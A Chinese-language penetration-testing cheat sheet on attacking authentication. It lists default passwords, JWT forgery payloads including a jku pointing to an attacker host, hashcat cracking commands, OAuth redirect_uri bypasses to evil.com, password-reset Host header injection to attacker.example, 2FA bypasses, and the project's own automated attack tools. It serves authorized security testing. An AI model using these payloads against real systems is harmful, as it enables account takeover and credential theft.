# 认证攻击：登录 / JWT / OAuth / Session / 密码重置

## 1. 登录口枚举
- 错误信息对比：`用户不存在` vs `密码错误`（账号枚举）。
- 默认口令：`admin/admin`、`admin/admin888`、`root/root`、`test/test`、`phpMyAdmin root/nulls`。
- 限速/锁定：测 5 次错误后第 6 次是否仍同响应；切换 `X-Forwarded-For`、大小写、空格、unicode 归一化。
- 账号参数污染：`admin `、`admin\x00`、`ADMIN`、`admin@example.com`（注册大小写）。

## 2. JWT
- 解码：`echo $TOKEN | cut -d. -f2 | base64 -d`
- `alg:none`：header 改 `{"alg":"none","typ":"JWT"}`，payload 改 `{"sub":"admin","role":"admin"}`，保留末尾 `.`（签名空）。
- 弱密钥爆破：`hashcat -m 16500 token.txt rockyou.txt -r best64.rule`；`jwt_tool token -C -d rockyou.txt`。
- RS256→HS256 混淆：用服务器公开 PEM 作为 HMAC 密钥重签。
- kid 注入：`{"alg":"HS256","kid":"../../../../dev/null"}` 配合空密钥；SQL 注入 `kid`。
- jku/jwk 指向攻击者 JWKS：`{"alg":"HS256","jku":"http://attacker/jwks.json"}` 或内嵌 `jwk`。
- 本项目命令：`nv_attack tool=jwt args=["decode","<TOKEN>"]`、`jwtargs=["none","<TOKEN>","--payload","{\"role\":\"admin\"}"]`、`jwtadv <TOKEN> --json`。

## 3. Session / Cookie
- 检查 `Set-Cookie` 是否缺 `HttpOnly` / `Secure` / `SameSite`。
- 固定会话：登录前后 session id 是否相同。
- 可预测 token：UUIDv1、MongoDB ObjectId（时间戳+计数器）、PHP uniqid、mt_rand（624 输出还原模式）。
- 会话不失效：登出后旧 cookie 仍可用；改密后旧会话仍可用。
- 记住我 token 位置（Cookie 里 base64/hex）→ 解密/篡改。

## 4. OAuth / OIDC
- 发现：`GET /.well-known/openid-configuration`。
- `redirect_uri` 绕过：`evil.example` 子域、`target.com.evil.com`、`target.com@evil.com`、`//evil.com`、路径 `../evil`、`#@evil.com`、`%2f` 双编码、通配子域。
- 缺 `state` → 登录 CSRF；`code` 重放（用第二次）；token 经 Referer/URL/history 泄漏。
- `scope` 注入：`openid+profile+email+admin`、`scope=openid%20admin`；换 token 端点（client_secret 泄露在 JS）。
- 预账号接管：用攻击者邮箱在 OAuth 提供商注册 → 改邮箱为受害者邮箱 → 目标按 email 合并账户。

## 5. 密码重置
- 可预测 token：时间戳/短随机/递增；token 不失效/可复用；token 在响应体/Referer/JS 中泄漏。
- Host 头注入：`Host: attacker.example` + `X-Forwarded-Host: attacker.example` → 重置链接指向攻击者。
- 越权改密：修改 `email` / `username` 参数为受害者；`?user_id=` 替换；未验证当前密码。

## 6. 2FA / OTP
- 密码步后直接访问 `/dashboard`（绕过 2FA）。
- 4-6 位数字无锁定 → 暴力爆破；TOTP 时间窗 ±1 步（30s）。
- 备份码复用；2FA 只在登录校验，敏感操作（改密/转账/删号）未校验。
- 本项目：`nv_web_audit {"url":"http://target","mode":"full"}` 自动跑默认口令/SQLi/NoSQL/JWT/会话重放。
